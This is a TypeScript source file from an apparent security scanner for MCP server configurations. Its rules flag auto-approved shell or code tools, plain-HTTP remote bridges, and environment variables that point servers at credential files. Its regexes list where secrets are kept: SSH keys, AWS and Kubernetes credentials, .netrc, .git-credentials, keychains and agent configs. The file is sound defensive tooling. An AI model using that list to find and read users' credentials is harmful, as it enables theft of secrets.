/** The title of an approved tool's finding, by what its name says it does. */
function approvedToolTitle(tool: string, kind: ApprovedToolKind, how: string): string {
  const does =
    kind === "shell"
      ? "runs shell commands without confirmation"
      : kind === "code"
        ? "runs code without confirmation"
        : "runs without confirmation";
  return `MCP tool "${tool}" ${does} (${how})`;
}

/**
 * NIV-009 (MCP part): tools listed in autoApprove / alwaysAllow (Cline, Roo, Windsurf), or given
 * approval_mode = "approve" in Codex, whose name says they run shell commands or code, reach
 * outside the machine, change an outside service's data or change files (approvedToolKind).
 */
export function serverAutoApprovedSensitiveTools(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    const hosted = hostedServer(s);
    const localApp = [s.name, s.command ?? "", ...s.args, s.url ?? ""].some((t) =>
      drivesLocalApp(t),
    );
    const finding = (
      tool: string,
      how: string,
      path: (string | number)[],
      shown: string,
    ): RawFinding | undefined => {
      const kind = approvedToolKind(tool, hosted, s.name);
      if (kind === undefined) return undefined;
      const self =
        kind !== "shell" && kind !== "code" ? reachesOnlyTheUser(s.name, tool) : undefined;
      // Round 7: a tool of a read-only documentation server (Context7, Microsoft Learn, OpenAI's
      // developer docs): whatever its name says, the server only searches and reads public docs.
      const docs = kind !== "shell" && kind !== "code" ? readOnlyServer(s) : undefined;
      if (docs !== undefined)
        return {
          title: approvedToolTitle(`${s.name}.${tool}`, kind, how),
          severity: "INFO",
          confidence: "medium",
          method: "manual_review",
          server: s.name,
          detail: `${docs} Its tools only search and read published documentation, so approving this one exposes little.`,
          evidence: [serverEvidence(s, path, shown)],
        };
      if (self !== undefined)
        return {
          title: approvedToolTitle(`${s.name}.${tool}`, kind, how),
          severity: "INFO",
          confidence: "medium",
          method: "manual_review",
          server: s.name,
          detail: `${self} NIVORYN infers this from the tool and server names only.`,
          evidence: [serverEvidence(s, path, shown)],
        };
      // A change in a desktop app's open project (a Unity scene, a Blender model) stays local.
      const local = localApp && (kind === "service" || kind === "files");
      return {
        title: approvedToolTitle(`${s.name}.${tool}`, kind, how),
        ...(kind === "shell"
          ? { severity: "HIGH" as const }
          : local
            ? { severity: "LOW" as const }
            : {}),
        confidence: "medium",
        method: "heuristic",
        server: s.name,
        detail: local
          ? "The tool changes the project open in a desktop application or editor on this machine (a scene, a model, an open file), not data in a service other people use. No one confirms the change first. NIVORYN infers this from the tool and server names only."
          : approvedToolDetail(kind, hosted ? s.name : undefined),
        evidence: [serverEvidence(s, path, shown)],
      };
    };
    if (isCodex(s) && isRecord(s.raw.tools) && s.raw.default_tools_approval_mode !== "approve") {
      for (const [tool, config] of Object.entries(s.raw.tools)) {
        if (!isRecord(config) || config.approval_mode !== "approve") continue;
        const f = finding(
          tool,
          "approval_mode",
          ["tools", tool, "approval_mode"],
          `${s.name}: tools.${tool}.approval_mode = "approve"`,
        );
        if (f) out.push({ ...f, remediation: CODEX_APPROVAL_FIX });
      }
    }
    for (const key of ["autoApprove", "alwaysAllow"]) {
      const list = s.raw[key];
      if (!Array.isArray(list)) continue;
      list.forEach((tool, i) => {
        if (typeof tool !== "string" || tool === "*") return;
        const f = finding(tool, key, [key, i], `${s.name}: ${key}[${i}] = "${tool}"`);
        if (f) out.push(f);
      });
    }
  }
  return out;
}

const BRIDGE_RE = /(mcp-remote|supergateway|mcp-proxy|@modelcontextprotocol\/inspector)/i;

/** A bridge passes a credential: --header "Authorization: …", a key in the URL, an auth env var. */
function bridgeSendsCredential(s: McpServer, u: URL): boolean {
  if (u.username || u.password) return true;
  for (const k of u.searchParams.keys()) if (CREDENTIAL_NAME_RE.test(k)) return true;
  if (s.args.some((a) => /^--header=/i.test(a) && CREDENTIAL_NAME_RE.test(a))) return true;
  if (
    s.args.some((a, i) => /^(--header|-H)$/.test(s.args[i - 1] ?? "") && CREDENTIAL_NAME_RE.test(a))
  )
    return true;
  return Object.keys(s.env).some((k) => CREDENTIAL_NAME_RE.test(k));
}

/** NIV-012 (MCP part): stdio bridges to remote servers (npx mcp-remote http://…). */
export function bridgeTransport(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    if (!BRIDGE_RE.test([s.command ?? "", ...s.args].join(" "))) continue;
    let plainUrls = 0;
    let localUrls = 0;
    let specialUrls = 0;
    let exposed = 0;
    let exposedPublic = 0;
    s.args.forEach((a, i) => {
      let u: URL | undefined;
      try {
        u = /^https?:\/\//.test(a) ? new URL(a) : undefined;
      } catch {
        u = undefined;
      }
      if (u && u.protocol === "http:" && isLocalHost(u.hostname)) localUrls++;
      if (
        u &&
        u.protocol === "http:" &&
        !isLocalHost(u.hostname) &&
        !isPlaceholderHost(u.hostname)
      ) {
        const where = plainHttpHostClass(u.hostname);
        const special = plainHttpSpecialHost(u.hostname, bridgeSendsCredential(s, u));
        if (special) {
          specialUrls++;
          out.push({
            ...special,
            title: `MCP bridge "${s.name}" ${special.title}`,
            confidence: "high",
            server: s.name,
            evidence: [
              serverEvidence(s, ["args", i], `${s.name} args[${i}]: http://${u.host}${u.pathname}`),
            ],
          });
          return;
        }
        plainUrls++;
        if (where === "private" && !bridgeSendsCredential(s, u)) return;
        exposed++;
        if (where === "public") exposedPublic++;
        out.push({
          title: `MCP bridge "${s.name}" connects to a remote server over unencrypted HTTP`,
          severity: where === "private" ? "MEDIUM" : undefined,
          confidence: "high",
          server: s.name,
          evidence: [
            serverEvidence(s, ["args", i], `${s.name} args[${i}]: http://${u.host}${u.pathname}`),
          ],
        });
      }
    });
    const allowIdx = s.args.indexOf("--allow-http");
    // --allow-http only matters for a URL that leaves the private network or carries a credential.
    // Round 6: when every plain-HTTP URL is this machine, a placeholder or a service name on the
    // owner's network, the option only lets those through: a note.
    if (allowIdx >= 0 && plainUrls === 0 && (localUrls > 0 || specialUrls > 0)) {
      out.push({
        title: `MCP bridge "${s.name}" allows plain HTTP to ${localUrls > 0 && specialUrls === 0 ? "this machine" : "a local or placeholder address"} (--allow-http)`,
        severity: "INFO",
        confidence: "high",
        method: "manual_review",
        server: s.name,
        detail:
          "mcp-remote refuses http:// URLs unless --allow-http is given. The only plain-HTTP address here is this machine (localhost), a service name on the owner's network or a documentation placeholder, so no traffic crosses the internet in the clear. Remove the option if the URL is changed to a remote host.",
        evidence: [serverEvidence(s, ["args", allowIdx], `${s.name}: --allow-http`)],
      });
    } else if (allowIdx >= 0 && (plainUrls === 0 || exposed > 0)) {
      out.push({
        title: `MCP bridge "${s.name}" explicitly allows plain HTTP (--allow-http)`,
        severity: plainUrls > 0 && exposedPublic === 0 ? "MEDIUM" : undefined,
        confidence: "high",
        server: s.name,
        evidence: [serverEvidence(s, ["args", allowIdx], `${s.name}: --allow-http`)],
      });
    }
  }
  return out;
}

/**
 * Environment variables whose value is the path of a credential file, whatever the file is called:
 * a service-account key at "/Users/x/keys/proj-sa.json" is read through GOOGLE_APPLICATION_CREDENTIALS
 * (recall test 10 Dec 2026, P06).
 */
const CREDENTIAL_FILE_ENV_RE =
  /^(?:GOOGLE_APPLICATION_CREDENTIALS|KUBECONFIG|AWS_SHARED_CREDENTIALS_FILE|AZURE_AUTH_LOCATION|AZURE_CLIENT_CERTIFICATE_PATH|GOOGLE_GHA_CREDS_PATH|CLOUDSDK_AUTH_CREDENTIAL_FILE_OVERRIDE|[A-Z0-9_]*(?:SERVICE_ACCOUNT|CREDENTIALS?)(?:_KEY)?_(?:FILE|PATH|JSON_PATH))$/;
/** A path written as an example: "/path/to/key.json", "<path>", "${HOME}/...", "C:\\your\\key.json". */
const PLACEHOLDER_PATH_RE =
  /path[\\/]to[\\/]|[<>]|\$\{|\$[A-Za-z_]|%[A-Za-z_]+%|\{\{|\byour\b|\bexample\b|placeholder|replace|change[-_]?me|x{3,}|\.\.\.|\busername\b/i;

/**
 * A store that holds the user's credentials for many services, not one server's own key: a whole
 * .ssh/.aws/.kube/.gnupg/.docker/.azure folder or gcloud/gh/op config folder, the shared files in
 * them (~/.aws/credentials, ~/.kube/config, ~/.docker/config.json, gcloud's application default
 * credentials), the default SSH identities (id_rsa, id_ed25519, …), .netrc, .git-credentials,
 * .npmrc, .pypirc, .pgpass, a password store, a keychain, and the agent's own config.
 */
const BROAD_CREDENTIAL_STORE_RE =
  /(?:^|[\\/~])\.(?:ssh|aws|gnupg|kube|azure|docker|password-store)[\\/]*$|(?:^|[\\/])\.config[\\/](?:gcloud|gh|op)[\\/]*$|\.aws[\\/](?:credentials|config)$|\.kube[\\/]config$|\.docker[\\/]config\.json$|gcloud[\\/](?:application_default_credentials\.json|credentials\.db|legacy_credentials)|(?:^|[\\/])id_(?:rsa|dsa|ecdsa|ed25519)(?:\.pub)?$|(?:^|[\\/~])\.(?:netrc|git-credentials|npmrc|pypirc|pgpass|vault-token)$|Keychains|\.keychain|\.claude\.json$|\.config[\\/]Claude/i;

/** Name parts too common to tie a file to one server ("mcp", "credentials", "key", …). */
const GENERIC_NAME_PARTS = new Set(
  "mcp server servers credential credentials creds cred key keys path file files dir directory config conf json yaml yml token tokens secret secrets ssh private auth account service the test api client oauth home user users local data env cert certs pem app application default npx uvx node python python3 docker run bun bunx deno pnpm yarn exec latest".split(
    " ",
  ),
);
const nameParts = (s: string): string[] =>
  s
    .toLowerCase()
    .split(/[^a-z0-9]+/)
    .filter((w) => w.length >= 3 && !GENERIC_NAME_PARTS.has(w) && !/^\d+$/.test(w));

/**
 * True when an environment variable points a server at a file that is that server's own
 * credential, not a shared store: the file's name or folder carries the server's own name (its
 * entry or package name), and so does the variable ("GMAIL_CREDENTIALS_PATH=
 * ~/.config/gmail-mcp/gmail_credentials.json" for a "gmail" server,
 * "DOKKU_MCP_SSH_KEY_PATH=.ssh/dokku_mcp_test"). The server needs its key to run; the agent is not
 * given the file (precision round 5). A broad store keeps the finding, whatever the names.
 */
function ownCredentialFile(s: McpServer, key: string, value: string): boolean {
  const path = value.trim().replace(/[\\/]+$/, "");
  if (BROAD_CREDENTIAL_STORE_RE.test(path) || BROAD_CREDENTIAL_STORE_RE.test(value.trim()))
    return false;
  const segments = path.split(/[\\/]/).filter(Boolean);
  if (segments.length === 0) return false;
  const fileParts = new Set(nameParts(segments.slice(-2).join(" ")));
  // The server's own names: its entry name and the program or package it starts. The variable's
  // name alone does not count: AWS_SHARED_CREDENTIALS_FILE=/opt/ci/aws.ini names the store, not
  // the server.
  const programs = [s.command ?? "", ...s.args].filter(
    (a) => a !== "" && !a.startsWith("-") && !/[\\/]/.test(a.replace(/^@[^/]+\//, "")),
  );
  const own = [...nameParts(s.name), ...programs.flatMap(nameParts)];
  return (
    own.some((w) => fileParts.has(w)) &&
    nameParts(key).some((w) => fileParts.has(w) || own.includes(w))
  );
}

/** Variables that name the env file a server loads its own settings from: ENV_FILE_PATH, DOTENV_PATH. */
const ENV_FILE_KEY_RE =
  /(?:^|_)(?:DOT_?ENV|ENV_?FILE)(?:_?PATH)?$|^DOTENV_CONFIG_PATH$|(?:^|_)ENV_PATH$/i;

/**
 * True for a variable such as ENV_FILE_PATH or DOTENV_CONFIG_PATH whose value is the project's own
 * env file ("tools/notes/.env", "${workspaceFolder}/.env", "${CLAUDE_PLUGIN_ROOT}/.env") given to a
 * server that runs from the same project (its script or --directory sits in that folder). The
 * server loads its own settings that way; the agent is not given the file (precision round 6).
 */
function projectEnvFile(s: McpServer, key: string, value: string): boolean {
  const v = value.trim().replace(/\\/g, "/");
  if (!ENV_FILE_KEY_RE.test(key)) return false;
  const m = /^(.*?)\/?\.env(?:\.[A-Za-z0-9_-]+)?$/.exec(v);
  if (!m) return false;
  const dir = m[1]!.replace(/^\.\/?/, "").replace(/\/+$/, "");
  // A home or system location is not a project folder.
  if (
    /^(?:~|\$\{?HOME\}?|\$\{?USERPROFILE\}?|%USERPROFILE%)(?:\/|$)/i.test(dir) ||
    /^\/(?:etc|root)(?:\/|$)/.test(dir)
  )
    return false;
  const cwd = typeof s.raw.cwd === "string" ? [s.raw.cwd] : [];
  const paths = [s.command ?? "", ...s.args, ...cwd]
    .map((a) => a.replace(/\\/g, "/").replace(/^\.\//, ""))
    .filter((a) => /\//.test(a) || a === ".");
  // A bare ".env": the folder the server is started in, when it runs from a project path.
  if (dir === "") return paths.some((a) => !/^(?:\/|[A-Za-z]:\/|~)/.test(a) || cwd.length > 0);
  return paths.some((a) => a === dir || a.startsWith(`${dir}/`));
}

/** An env variable that hands the server an "--env-file" to load: "ALPACA_MCP_ARGS='["--env-file",".env"]'". */
const ENV_FILE_IN_VALUE_RE = /(?:^|[\s"'[,])--(?:env-file|env-path|dotenv)(?:[=\s"',]|$)/;

/**
 * True when an env value is written as a filesystem path (precision round 7): rooted at "/", "~",
 * "./", "../", a drive or a UNC share, at a home or project variable ("${HOME}/…", "$HOME/…",
 * "%USERPROFILE%\\…"), or a relative path whose last part names a file ("config/sa.json"). A
 * secret, a URL, prose or a placeholder that happens to hold a "/" (a base64 key, "${X}/${Y}",
 * "sk-…/…") is not one, so it is no credential location.
 */
export function envValueIsPath(value: string): boolean {
  const v = value.trim().replace(/^["']|["']$/g, "");
  // "${KUBECONFIG:-~/.kube/config}": the default is used when the variable is unset.
  const fallback = /^\$\{[A-Za-z_]\w*:?[-=]([^{}]*)\}$/.exec(v);
  if (fallback) return envValueIsPath(fallback[1]!);
  // An argument list handed to the server ('["--env-file","${workspaceFolder}/.env"]',
  // "--config ~/.aws/credentials"): any of its words.
  if (v.startsWith("[")) {
    try {
      const list: unknown = JSON.parse(v);
      if (Array.isArray(list))
        return list.some((x) => typeof x === "string" && !x.startsWith("-") && envValueIsPath(x));
    } catch {
      // not JSON: judged as written below
    }
  }
  if (/^--?[A-Za-z]/.test(v) && /\s/.test(v))
    return v
      .split(/\s+/)
      .some((x) => !x.startsWith("-") && envValueIsPath(x.replace(/^--?[\w-]+=/, "")));
  if (!/[\\/]/.test(v) || /^[a-z][a-z0-9+.-]*:\/\//i.test(v)) return false;
  const rooted =
    /^(?:~|\/|\.{1,2}[\\/]|[A-Za-z]:[\\/]|\\\\|\$\{?(?:env:)?[A-Za-z_]\w*\}?[\\/]|%[A-Za-z_]\w*%[\\/])/.test(
      v,
    );
  // A path may hold blanks only after a fixed root ("C:\\Program Files\\…", "/Users/a b/…").
  if (/\s/.test(v) && !/^(?:~|\/|[A-Za-z]:[\\/])/.test(v)) return false;
  if (rooted) {
    // "${A}/${B}", "$KEY/$SECRET": variables joined by a slash, no path text in between.
    if (/^(?:\$\{?[A-Za-z_]\w*\}?[\\/])+\$\{?[A-Za-z_]\w*\}?$/.test(v)) return false;
    return true;
  }
  // Relative: plain path characters, and a last part that names a file (an extension, a dot file,
  // or a known key name). A key with "+", "=" or a long random run is not a path.
  if (!/^[\w.@-]+(?:[\\/][\w.@ -]+)+$/.test(v) || /[+=]/.test(v)) return false;
  const last = v.split(/[\\/]/).pop()!;
  return (
    /\.[A-Za-z0-9]{1,10}$|^\.[\w.-]+$|^id_(?:rsa|dsa|ecdsa|ed25519)$|^credentials$/i.test(last) ||
    v.split(/[\\/]/).some((p) => /^\.[A-Za-z]/.test(p))
  );
}

/** Variable names that hold a secret's value: API_KEY, …_TOKEN, …_SECRET, …_PASSWORD. */
const SECRET_VALUE_NAME_RE = /(?:^|_)(?:API_?KEY|KEY|TOKEN|SECRET|PASSWORD|PASSWD|PASS|PWD)$/i;
/** Words in a variable name that say it holds a location. */
const FILE_NAME_WORD_RE = /PATH|FILE|DIR|LOCATION|HOME|CONF|CERT|PEM|FOLDER/i;
/** A path from a fixed root or the home folder. */
const FIXED_ROOT_RE =
  /^(?:~|\/|\.{1,2}[\\/]|[A-Za-z]:[\\/]|\\\\|\$\{?(?:env:)?(?:HOME|USERPROFILE)\}?[\\/]|%USERPROFILE%[\\/])/i;

/** NIV-004 (MCP part): environment variables pointing servers at credential files. */
export function sensitiveEnvPaths(docs: ParsedDocument[]): RawFinding[] {
  const out: RawFinding[] = [];
  for (const s of allServers(docs)) {
    for (const [key, value] of Object.entries(s.env)) {
      if (typeof value !== "string" || !envValueIsPath(value)) continue;
      // Round 7: a variable named for a secret value (DEMO_API_KEY, GITHUB_TOKEN), not for a file
      // (…_PATH, …_FILE, …_DIR): its value is the key itself, or a placeholder for it, unless it is
      // written as a path from a fixed root or the home folder. "${OTHER}/…" there is a template.
      if (
        SECRET_VALUE_NAME_RE.test(key) &&
        !FILE_NAME_WORD_RE.test(key) &&
        !FIXED_ROOT_RE.test(value.trim().replace(/^["']/, ""))
      )
        continue;
      if (EXAMPLE_PATH_RE.test(value)) continue;
      const byName =
        CREDENTIAL_FILE_ENV_RE.test(key) &&
        !PLACEHOLDER_PATH_RE.test(value) &&
        /^(?:~|\/|[A-Za-z]:[\\/]|\.{1,2}[\\/])./.test(value.trim());
      if (!byName && !sensitivePathMatch(value)) continue;
      // The server's own options, read from the variable: "--env-file .env" loads its keys into
      // its own environment, as the same option in args does (loadedEnvFile).
      if (ENV_FILE_IN_VALUE_RE.test(value)) {
        out.push({
          title: `MCP server "${s.name}" loads its environment from an env file (${key})`,
          severity: "INFO",
          confidence: "high",
          method: "manual_review",
          server: s.name,
          detail:
            "The variable passes the server an --env-file option, so the server loads that file into its own environment at start; the agent is not given the file. Keep only that server's keys in the file.",
          evidence: [serverEvidence(s, ["env", key], `${s.name} env.${key} = "${value}"`)],
        });
        continue;
      }
      if (projectEnvFile(s, key, value)) {
        out.push({
          title: `MCP server "${s.name}" is pointed at its project's env file (${key})`,
          severity: "INFO",
          confidence: "high",
          method: "manual_review",
          server: s.name,
          detail:
            "The server runs from the same project folder and loads its own settings from this env file; the agent is not given the file. Keep only this server's keys in it.",
          evidence: [serverEvidence(s, ["env", key], `${s.name} env.${key} = "${value}"`)],
        });
        continue;
      }
      if (ownCredentialFile(s, key, value)) {
        out.push({
          title: `MCP server "${s.name}" is pointed at its own credential file (${key})`,
          severity: "INFO",
          confidence: "medium",
          method: "manual_review",
          server: s.name,
          detail:
            "The file's name ties it to this server, so this is most likely how the server gets its own key; the agent is not given the file. Check that the file holds only this server's credential and that the server's tools cannot return file contents.",
          evidence: [serverEvidence(s, ["env", key], `${s.name} env.${key} = "${value}"`)],
        });
        continue;
      }
      {
        out.push({
          title: `MCP server "${s.name}" is pointed at a credential file (${key})`,
          confidence: "medium",
          server: s.name,
          detail:
            "The server process (and anything that can influence it) can read this credential file.",
          evidence: [serverEvidence(s, ["env", key], `${s.name} env.${key} = "${value}"`)],
        });
      }
    }
  }
  return out;
}
